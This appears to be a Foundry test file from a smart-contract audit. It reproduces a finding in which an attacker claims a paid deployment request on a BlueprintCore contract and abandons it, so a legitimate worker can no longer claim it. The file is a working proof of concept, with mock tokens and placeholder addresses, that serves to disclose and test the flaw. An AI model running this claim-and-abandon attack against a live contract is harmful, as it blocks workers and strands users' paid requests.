// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import {BlueprintCore} from "../src/BlueprintCore.sol";

contract Exploit_108_L03_r1 is ExhibitHarness {
    address constant USER = address(0xB0B);
    address constant WORKER = address(0xC0FFEE);
    address constant ATTACKER = address(0xBAD);

    function _setup() internal returns (bytes32 pid1, bytes32 rid1, bytes32 pid2, bytes32 rid2) {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(USER, 500e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), 500e18);

        pid1 = keccak256("project-1");
        vm.prank(USER);
        rid1 = blueprint.createAgentWithToken(pid1, "prop1", address(0), "https://srv", address(mockToken));

        pid2 = keccak256("project-2");
        vm.prank(USER);
        rid2 = blueprint.createAgentWithToken(pid2, "prop2", address(0), "https://srv", address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        (bytes32 pid1, bytes32 rid1, bytes32 pid2, bytes32 rid2) = _setup();

        // Legitimate worker claims the first paid request.
        vm.prank(WORKER);
        bool okBefore = _probe(
            "claimDeployment",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid1, rid1))
        );
        assertTrue(okBefore, "legit claim before attack failed");

        // Attacker claims the second paid request and abandons it (no proof).
        _attacker(ATTACKER);
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, rid2);

        // Legitimate worker can no longer claim the fresh request.
        vm.prank(WORKER);
        bool okAfter = _probe(
            "claimDeployment",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid2, rid2))
        );
        assertFalse(okAfter, "legit claim after attack should revert");
    }
}
